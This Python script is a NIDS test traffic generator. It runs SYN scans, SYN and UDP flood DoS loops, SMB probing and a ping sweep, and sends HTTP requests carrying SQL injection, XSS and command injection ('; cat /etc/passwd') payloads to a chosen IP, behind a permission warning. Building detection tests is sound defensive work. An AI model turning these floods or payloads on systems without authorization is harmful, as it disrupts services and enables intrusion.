#!/usr/bin/env python3
"""
NIDS Test Attack Generator
Generates various types of network attacks for testing detection capabilities
"""

import socket
import threading
import time
import random
import subprocess
import sys
from scapy.all import *

class AttackGenerator:
    def __init__(self, target_ip="192.168.1.10"):
        self.target_ip = target_ip
        self.source_ports = list(range(1024, 65535))
        self.common_ports = [21, 22, 23, 25, 53, 80, 110, 143, 443, 993, 995, 3389]
        
    def port_scan_attack(self, scan_type="syn"):
        """Generate port scan attack"""
        print(f"[ATTACK] Starting {scan_type.upper()} port scan against {self.target_ip}")
        
        if scan_type == "syn":
            for port in self.common_ports:
                try:
                    packet = IP(dst=self.target_ip)/TCP(dport=port, flags="S")
                    send(packet, verbose=0)
                    time.sleep(0.1)
                except Exception as e:
                    print(f"Error in SYN scan: {e}")
        
        elif scan_type == "connect":
            for port in self.common_ports:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(1)
                    result = sock.connect_ex((self.target_ip, port))
                    sock.close()
                    time.sleep(0.1)
                except Exception as e:
                    print(f"Error in connect scan: {e}")
        
        print(f"[ATTACK] Port scan completed")
    
    def brute_force_ssh(self, username="admin", password_list=None):
        """Simulate SSH brute force attack"""
        if password_list is None:
            password_list = ["password", "123456", "admin", "root", "test", "guest"]
        
        print(f"[ATTACK] Starting SSH brute force against {self.target_ip}")
        
        for password in password_list:
            try:
                # Simulate SSH connection attempt
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(2)
                result = sock.connect_ex((self.target_ip, 22))
                sock.close()
                
                print(f"[ATTACK] SSH attempt: {username}:{password}")
                time.sleep(1)
                
            except Exception as e:
                print(f"Error in SSH brute force: {e}")
        
        print("[ATTACK] SSH brute force completed")
    
    def dos_attack(self, attack_type="syn_flood", duration=30):
        """Generate DoS attack"""
        print(f"[ATTACK] Starting {attack_type} DoS attack for {duration} seconds")
        
        start_time = time.time()
        
        if attack_type == "syn_flood":
            while time.time() - start_time < duration:
                try:
                    src_port = random.choice(self.source_ports)
                    dst_port = random.choice([80, 443, 8080])
                    
                    packet = IP(dst=self.target_ip)/TCP(sport=src_port, dport=dst_port, flags="S")
                    send(packet, verbose=0)
                    
                except Exception as e:
                    print(f"Error in SYN flood: {e}")
                    break
        
        elif attack_type == "udp_flood":
            while time.time() - start_time < duration:
                try:
                    src_port = random.choice(self.source_ports)
                    dst_port = random.choice([53, 123, 161])
                    
                    packet = IP(dst=self.target_ip)/UDP(sport=src_port, dport=dst_port)/"A"*1024
                    send(packet, verbose=0)
                    
                except Exception as e:
                    print(f"Error in UDP flood: {e}")
                    break
        
        print(f"[ATTACK] DoS attack completed")
    
    def malicious_payload_attack(self):
        """Generate attacks with malicious payloads"""
        print(f"[ATTACK] Starting malicious payload attacks against {self.target_ip}")
        
        # SQL Injection payload
        sql_payload = "' OR '1'='1' UNION SELECT * FROM users--"
        
        # XSS payload
        xss_payload = "<script>alert('XSS')</script>"
        
        # Command injection payload
        cmd_payload = "; cat /etc/passwd"
        
        # Shell code (NOP sled)
        shellcode_payload = "\x90" * 100 + "\xcc" * 4
        
        payloads = [
            ("SQL Injection", sql_payload),
            ("XSS Attack", xss_payload),
            ("Command Injection", cmd_payload),
            ("Shell Code", shellcode_payload)
        ]
        
        for attack_name, payload in payloads:
            try:
                print(f"[ATTACK] Sending {attack_name} payload")
                
                # Send HTTP request with malicious payload
                http_request = f"GET /?input={payload} HTTP/1.1\r\nHost: {self.target_ip}\r\n\r\n"
                
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(2)
                sock.connect((self.target_ip, 80))
                sock.send(http_request.encode())
                sock.close()
                
                time.sleep(1)
                
            except Exception as e:
                print(f"Error sending {attack_name}: {e}")
        
        print("[ATTACK] Malicious payload attacks completed")
    
    def reconnaissance_attack(self):
        """Generate reconnaissance activities"""
        print(f"[ATTACK] Starting reconnaissance against {self.target_ip}")
        
        # ICMP ping sweep
        print("[ATTACK] ICMP ping sweep")
        for i in range(1, 11):
            try:
                packet = IP(dst=f"192.168.1.{i}")/ICMP()
                send(packet, verbose=0)
                time.sleep(0.2)
            except Exception as e:
                print(f"Error in ping sweep: {e}")
        
        # DNS enumeration
        print("[ATTACK] DNS enumeration")
        dns_queries = ["www", "mail", "ftp", "admin", "test", "dev"]
        for subdomain in dns_queries:
            try:
                packet = IP(dst="8.8.8.8")/UDP(dport=53)/DNS(rd=1, qd=DNSQR(qname=f"{subdomain}.example.com"))
                send(packet, verbose=0)
                time.sleep(0.5)
            except Exception as e:
                print(f"Error in DNS enumeration: {e}")
        
        print("[ATTACK] Reconnaissance completed")
    
    def lateral_movement_attack(self):
        """Simulate lateral movement activities"""
        print(f"[ATTACK] Starting lateral movement simulation")
        
        # SMB enumeration
        smb_ports = [139, 445]
        internal_ips = ["192.168.1.5", "192.168.1.15", "192.168.1.25"]
        
        for ip in internal_ips:
            for port in smb_ports:
                try:
                    print(f"[ATTACK] SMB connection attempt to {ip}:{port}")
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(1)
                    result = sock.connect_ex((ip, port))
                    sock.close()
                    time.sleep(0.5)
                except Exception as e:
                    print(f"Error in lateral movement: {e}")
        
        print("[ATTACK] Lateral movement simulation completed")
    
    def data_exfiltration_attack(self):
        """Simulate data exfiltration"""
        print(f"[ATTACK] Starting data exfiltration simulation")
        
        # Large data transfer simulation
        try:
            large_data = "A" * 1000000  # 1MB of data
            
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            sock.connect((self.target_ip, 80))
            
            http_request = f"POST /upload HTTP/1.1\r\nHost: {self.target_ip}\r\nContent-Length: {len(large_data)}\r\n\r\n{large_data}"
            sock.send(http_request.encode())
            sock.close()
            
            print("[ATTACK] Large data transfer completed")
            
        except Exception as e:
            print(f"Error in data exfiltration: {e}")
    
    def run_all_attacks(self):
        """Run all attack simulations"""
        print("="*50)
        print("NIDS ATTACK SIMULATION STARTING")
        print("="*50)
        
        attacks = [
            ("Port Scan", lambda: self.port_scan_attack("syn")),
            ("SSH Brute Force", lambda: self.brute_force_ssh()),
            ("DoS Attack", lambda: self.dos_attack("syn_flood", 10)),
            ("Malicious Payloads", self.malicious_payload_attack),
            ("Reconnaissance", self.reconnaissance_attack),
            ("Lateral Movement", self.lateral_movement_attack),
            ("Data Exfiltration", self.data_exfiltration_attack)
        ]
        
        for attack_name, attack_func in attacks:
            print(f"\n--- {attack_name} ---")
            try:
                attack_func()
            except Exception as e:
                print(f"Error in {attack_name}: {e}")
            
            print(f"Waiting 5 seconds before next attack...")
            time.sleep(5)
        
        print("\n" + "="*50)
        print("ATTACK SIMULATION COMPLETED")
        print("="*50)

def main():
    if len(sys.argv) > 1:
        target_ip = sys.argv[1]
    else:
        target_ip = input("Enter target IP address (default: 192.168.1.10): ") or "192.168.1.10"
    
    print(f"Target IP: {target_ip}")
    print("WARNING: This script generates network attacks for testing purposes only.")
    print("Only use against systems you own or have explicit permission to test.")
    
    confirm = input("Do you want to continue? (yes/no): ")
    if confirm.lower() != 'yes':
        print("Attack simulation cancelled.")
        return
    
    generator = AttackGenerator(target_ip)
    
    print("\nSelect attack type:")
    print("1. Port Scan")
    print("2. SSH Brute Force")
    print("3. DoS Attack")
    print("4. Malicious Payloads")
    print("5. Reconnaissance")
    print("6. Lateral Movement")
    print("7. Data Exfiltration")
    print("8. Run All Attacks")
    
    choice = input("Enter choice (1-8): ")
    
    if choice == "1":
        generator.port_scan_attack()
    elif choice == "2":
        generator.brute_force_ssh()
    elif choice == "3":
        generator.dos_attack()
    elif choice == "4":
        generator.malicious_payload_attack()
    elif choice == "5":
        generator.reconnaissance_attack()
    elif choice == "6":
        generator.lateral_movement_attack()
    elif choice == "7":
        generator.data_exfiltration_attack()
    elif choice == "8":
        generator.run_all_attacks()
    else:
        print("Invalid choice")

if __name__ == "__main__":
    main()